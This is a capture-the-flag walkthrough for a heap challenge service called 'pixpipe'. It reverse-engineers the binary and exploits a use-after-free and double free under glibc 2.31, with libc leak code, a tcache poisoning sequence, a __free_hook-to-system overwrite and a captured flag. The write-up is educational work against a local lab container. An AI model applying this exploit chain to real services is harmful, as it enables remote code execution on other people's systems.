# pixpipe walkthrough

I solved this on WSL against `127.0.0.1:1339` with the stripped handout, container
glibc 2.31, `objdump`, `pwndbg`, and pwntools. Offsets like `0x13fd` are file
VAs — add the PIE base from `vmmap` in gdb. Every claim below has the dump that
made me believe it.

```bash
cd pwn-challenges/pixpipe && docker compose up -d --build
objdump -d -M intel pixpipe > solve/pixpipe.asm
bash solve/setup_and_pwndbg.sh    # local binary + libc for pwndbg
LOG=info /opt/venv/bin/python solve/solve.py
```

---

## First contact

I `nc`’d in and the service announced itself. That alone told me this was a
daemon, not a menu.

```text
$ nc 127.0.0.1 1339
<< b'pixpipe/1.0 ready\n'
```

`file` and checksec killed a bunch of lazy plans before I touched a single
opcode. Stripped PIE, Full RELRO, canary, NX, FORTIFY — so no symbol shopping,
no GOT writes, no blind stack ROP.

```text
$ file pixpipe
ELF 64-bit LSB pie executable, x86-64 ... stripped

$ python3 -c 'from pwn import *; print(ELF("pixpipe",checksec=False).checksec())'
RELRO:      Full RELRO
Stack:      Canary found
NX:         NX enabled
PIE:        PIE enabled
FORTIFY:    Enabled
```

Dynamic imports confirmed it was a heap service with stack guards somewhere:

```text
$ nm -D pixpipe | grep -E 'malloc|free|read|write|stack_chk'
                 U free@GLIBC_2.2.5
                 U malloc@GLIBC_2.2.5
                 U read@GLIBC_2.2.5
                 U write@GLIBC_2.2.5
                 U __stack_chk_fail@GLIBC_2.4
```

---

## Strings — where the bugs usually hide

I always `strings` a stripped binary before drowning in asm. Three different
“we freed something” messages is a smell I’ve learned to trust.

```text
$ strings -a -t x pixpipe | grep -E 'OK |ERR |PONG|RENDER|plane|overlay'
  2017 OK plane %d
  202e pixpipe/1.0 ready
  2041 ERR magic
  2058 PONG
  206a ERR discarded
  2079 OK discarded
  2087 OK reclaimed
  2095 ERR empty
  20a0 OK overlay %d
  20af OK dropped
  20bb RENDER %u
  20c6 OK rendered
```

`discarded` / `reclaimed` / `dropped` means multiple free paths. In real code
one of those is careful and one is sloppy. I xref’d each `lea rdi, [rip+…]` in
the disassembly until those strings labeled the handlers for me.

---

## Main loop — recover the protocol from assembly

Around `0x1160` the binary setvbufs stdio, prints the banner, then sits in a
loop reading a fixed 16-byte header. The magic and opcode bound are literal:

```asm
11f0:  mov  esi, 0x10
11f5:  mov  rdi, rbp
11f8:  call <read_full>                 ; read exactly 16 bytes
1201:  cmp  DWORD PTR [rsp], 0x50584950 ; magic "PIXP"
1208:  jne  <ERR magic>
120e:  mov  edi, DWORD PTR [rsp+0xc]    ; length
1212:  cmp  edi, 0x1000
1218:  ja   <ERR length>
121a:  cmp  DWORD PTR [rsp+0x4], 0xc    ; op <= 12
121f:  ja   <ERR op>
1225:  mov  eax, DWORD PTR [rsp+0x4]
1229:  movsxd rax, DWORD PTR [rbx+rax*4]
122d:  add  rax, rbx
1230:  notrack jmp rax                  ; jump table dispatch
```

`rbx` was loaded earlier as the table base:

```asm
1185:  lea  rbx, [rip+0xf54]            ; # 20e0  jump table
1171:  lea  r14, [rip+0x2ee8]           ; # 4060  overlays[]
117c:  lea  r12, [rip+0x2f5d]           ; # 40e0  planes[]
```

I dumped the jump table from the file and suddenly every opcode had a name
without symbols:

```text
$ python3 solve/dump_jmptab.py
opcode jump table @ 0x20e0
  op  1 PING           -> 0x1491
  op  2 PUT_PLANE      -> 0x1487
  op  3 EDIT_PLANE     -> 0x1469
  op  4 GET_PLANE      -> 0x143c
  op  5 DISCARD        -> 0x13fd
  op  6 RECLAIM        -> 0x13c9
  op  7 PUT_OVERLAY    -> 0x1394
  op  8 EDIT_OVERLAY   -> 0x1348
  op  9 GET_OVERLAY    -> 0x1316
  op 10 DROP_OVERLAY   -> 0x12d0
  op 11 RENDER         -> 0x1272
  op 12 QUIT           -> 0x1264
```

Live proof the frame is real:

```text
>> 50495850010000000000000000000000   # magic|op=1|id=0|len=0
<< b'PONG\n'
```

Every handler indexes slots with `shl rax, 4`, so the struct is 16 bytes —
`{ void *buf; uint32_t size; uint32_t flags; }`, eight planes and eight
overlays. That’s not a guess; it’s what the shifts force.

---

## PUT sizes — why 0x68 and 0x418 exist

The allocator helper only accepts two lengths. Asm doesn’t lie:

```asm
1758:  cmp  ebp, 0x68
175b:  je   alloc
175d:  cmp  ebp, 0x418
1763:  je   alloc
1765:  lea  rdi, "ERR size"
...
17be:  call malloc@plt
17d0:  mov  QWORD PTR [r12], rdi       ; planes[idx].buf = p
17e5:  mov  DWORD PTR [r12+0x8], ebp   ; .size
```

Live:

```text
>> PUT_PLANE length=0x68 + 'A'*0x68
<< b'OK plane 0\n'
```

Overlay put also hard-requires `0x68` (`cmp edi, 0x68` near the overlay path)
and mallocs into `r14`’s table. Same tcache bin, different name. That’s the
collision primitive I wanted.

---

## The three frees — read them side by side

This is the whole challenge. I found three `call free@plt` sites and diff’d
what happens after each call.

### DISCARD — free, set flag, keep pointer

```asm
140a:  lea  r15, [r12+rax]             ; &planes[id]
140e:  mov  rdi, QWORD PTR [r15]
1416:  test BYTE PTR [r15+0xc], 1      ; already discarded?
141b:  jne  <ERR discarded>
1421:  call free@plt
1426:  or   DWORD PTR [r15+0xc], 1     ; flags |= DISCARDED
142b:  lea  rdi, "OK discarded"
; **** no mov QWORD PTR [r15], 0 ****
```

Live confirmation:

```text
>> DISCARD id=0
<< b'OK discarded\n'
>> GET_PLANE id=0
<< next = 0x0
   key  = 0x6264ae209010
```

My payload was gone; tcache metadata was there. UAF read is real. EDIT still
returned `OK` on that id, so UAF write is real too.

### RECLAIM — free again, still no NULL

```asm
13da:  mov  rdi, QWORD PTR [r12+rax]   ; planes[id].buf
13de:  test rdi, rdi
13e1:  je   <ERR empty>
13e7:  call free@plt
13ec:  lea  rdi, "OK reclaimed"
; **** again no NULL store ****
```

It never checks the discarded flag. Static said double free. Dynamic punched
me for skipping the key clear:

```text
<< b'OK discarded\n'
>> RECLAIM id=0
<< b'free(): double free detected in tcache 2\n'
<< EOF
```

That’s glibc 2.31’s tcache key. I UAF-edited sixteen zero bytes first, then
reclaim worked:

```text
>> EDIT_PLANE id=0, 0x68 zeros
<< b'OK\n'
>> RECLAIM id=0
<< b'OK reclaimed\n'
>> GET_PLANE id=0
<< next = 0x6264ae2092a0    # self-loop
   key  = 0x6264ae209010
```

Pointer still alive after DF. Exactly what the missing NULL promised.

### DROP_OVERLAY — the careful free

```asm
12f1:  call free@plt
12f6:  mov  QWORD PTR [r15], 0         ; NULL
1304:  mov  QWORD PTR [r15+0x8], 0
12fd:  lea  rdi, "OK dropped"
```

I saved DROP as the trigger later. When one path nulls and another doesn’t,
you’ve found the bug by contrast.

---

## Debugger — count 1 then count 2

Asm can claim DF; pwndbg has to show the freelist. After PUT + DISCARD only:

```text
pwndbg> tcachebins
0x70 [  1]: 0x568f0d4ee2a0 ◂— 0

Free chunk (tcachebins) | PREV_INUSE
Addr: 0x568f0d4ee290
Size: 0x70 (with flag bits: 0x71)
fd: 0x00
```

After key-clear + RECLAIM:

```text
pwndbg> tcachebins
0x70 [  2]: 0x568f0d4ee2a0 ◂— 0x568f0d4ee2a0

Free chunk (tcachebins) | PREV_INUSE
Addr: 0x568f0d4ee290
Size: 0x70 (with flag bits: 0x71)
fd: 0x568f0d4ee2a0
```

Count two, self-loop. That dump is why the double free isn’t optional flavor —
it’s how you keep tcache willing to hand out a fake chunk.

I learned that the hard way. Early on I poisoned after a single free, GET
showed `next = __free_hook`, and I felt clever. Second overlay still came back
as `heap+0x70`. Count had dropped to zero on the first malloc; tcache ignored
the poisoned head. Silent failure. DF exists to stop that.

---

## Libc leak — unsorted UAF live

Small frees stay in tcache (no libc pointers). The `0x418` size from the
allocator compares exists for this. Live session:

```text
<< b'pixpipe/1.0 ready\n'
>> PUT_PLANE 0x418
<< b'OK plane 0\n'
>> PUT_PLANE 0x68              # guard so it doesn’t consolidate into top
<< b'OK plane 1\n'
>> DISCARD 0
<< b'OK discarded\n'
<< UAF unsorted fd = 0x740dc4fd4be0
   first 16: e04bfdc40d740000 e04bfdc40d740000
   libc base = 0x740dc4de8000
   system    = 0x740dc4e3a290
   free_hook = 0x740dc4fd6e48
```

With Full RELRO and PIE, `__free_hook` is the writable target that doesn’t need
a binary leak. RENDER I had already written off — canary check and
`__stack_chk_fail` in the binary, length clamped. Wrong mountain.

---

## The win, live

Poison after DF so the list is `V → __free_hook` with count 2. First overlay
pops V. Second overlay is the write of `system`. Third overlay holds
`/bin/sh\0`, DROP fires the clean free into the hooked path. Don’t wait for
`OK dropped` — hooked free won’t return until the shell exits.

```text
[+] Opening connection to 127.0.0.1 on port 1339: Done
[*] b'OK plane 0'
[*] b'OK plane 1'
[*] unsorted fd 0x7b811108cbe0
[+] libc 0x7b8110ea0000
[*] system=0x7b8110ef2290 __free_hook=0x7b811108ee48
[*] b'OK plane 2'
[*] b'OK overlay 0'
[*] b'OK overlay 1'
[+] __free_hook = system
[*] b'OK overlay 2'
[*] b'flag{px_d0uble_fr33_0v3rlay_r3u53_r0p}\r\nOK dropped\n'
flag{px_d0uble_fr33_0v3rlay_r3u53_r0p}
```

---

## How `solve.py` maps to what we proved

`hdr()` is the 16-byte struct from the main-loop asm (`cmp … 0x50584950`,
length at `[rsp+0xc]`). Opcode constants are the jump-table entries we dumped.
`PLANE_SZ` / `PLANE_LARGE` are the two `cmp ebp` immediates.

```python
def hdr(op, id_=0, length=0):
    return struct.pack("<IIII", MAGIC, op, id_, length)  # proven at 0x11f0–0x1230
```

Leak block is the unsorted session above — and the `recvn(PLANE_LARGE - 8)`
after reading eight bytes exists because GET dumps the **full** size; skip it
and your next status line is garbage. I desynced myself once. Not again.

```python
discard(io, p0)
leak = u64(get_plane(io, p0, 8))
io.recvn(PLANE_LARGE - 8)   # drain the rest of the UAF dump
```

DF block is exactly the debugger story: clear key, reclaim for count 2, poison
fd, two overlays onto `__free_hook`.

```python
discard(io, victim)
edit_plane(io, victim, p64(0) + p64(0))                 # kills tcache key abort
reclaim(io, victim)                                     # pwndbg: 0x70 [2] self-loop
edit_plane(io, victim, p64(free_hook) + p64(0))
put_overlay(io, b"P" * PLANE_SZ)                        # pop V
put_overlay(io, p64(system) + b"\x00" * (PLANE_SZ - 8)) # write hook
```

Trigger uses DROP — the free that static RE showed actually nulls — and does
not block on the reply:

```python
sh = put_overlay(io, b"/bin/sh\x00".ljust(PLANE_SZ, b"\x00"))
io.send(hdr(OP_DROP_OVERLAY, sh, 0))   # free → system; don't recv OK dropped
io.sendline(b"cat /flag")
```

---

## What burned me, with proof

The tcache key abort is the stderr line above — edit zeros before reclaim.
The count=1 poison fail is why pwndbg must show `[  2]` before you trust the
fake chunk. Stack/RENDER died on checksec plus `__stack_chk_fail`. The DROP
hang is what happens if you `recvline` for `OK dropped` while `system` still
owns the process. Protocol desync is forgetting to drain a full GET after a
partial read.

Reverse the frees until one path is clearly sloppy, prove it with live UAF and
`tcachebins`, respect 2.31’s key and count, then let mitigations push you to
`__free_hook`. The service skin is realistic; the bug is still a dangling free
— you just have to catch it in assembly and make the debugger agree.
